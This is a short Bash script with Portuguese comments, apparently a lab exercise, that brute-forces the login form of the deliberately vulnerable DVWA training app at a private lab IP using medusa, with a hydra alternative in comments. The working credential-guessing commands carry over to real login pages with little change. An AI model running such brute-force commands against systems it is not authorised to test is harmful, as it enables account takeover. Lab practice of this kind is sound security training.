#!/usr/bin/env bash
# Cenário 2 - Força bruta no formulário web do DVWA (Brute Force, Security = Low)
# Uso: ./dvwa_bruteforce.sh [IP_ALVO] [PHPSESSID]
# Capture o PHPSESSID logando no DVWA (admin/password) e lendo os cookies no navegador.
set -euo pipefail

ALVO="${1:-192.168.56.102}"
SID="${2:-COLE_SEU_PHPSESSID_AQUI}"
USERS="wordlists/users.txt"
PASS="wordlists/pass.txt"

echo "[*] Força bruta no DVWA contra ${ALVO}"
medusa -h "${ALVO}" -U "${USERS}" -P "${PASS}" -M web-form -t 2 \
  -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
  -m FORM-DATA:"GET?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m "HEADER:Cookie: PHPSESSID=${SID}; security=low"

# Alternativa com hydra:
# hydra ${ALVO} http-get-form \
#   "/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=${SID}; security=low" \
#   -L ${USERS} -P ${PASS}
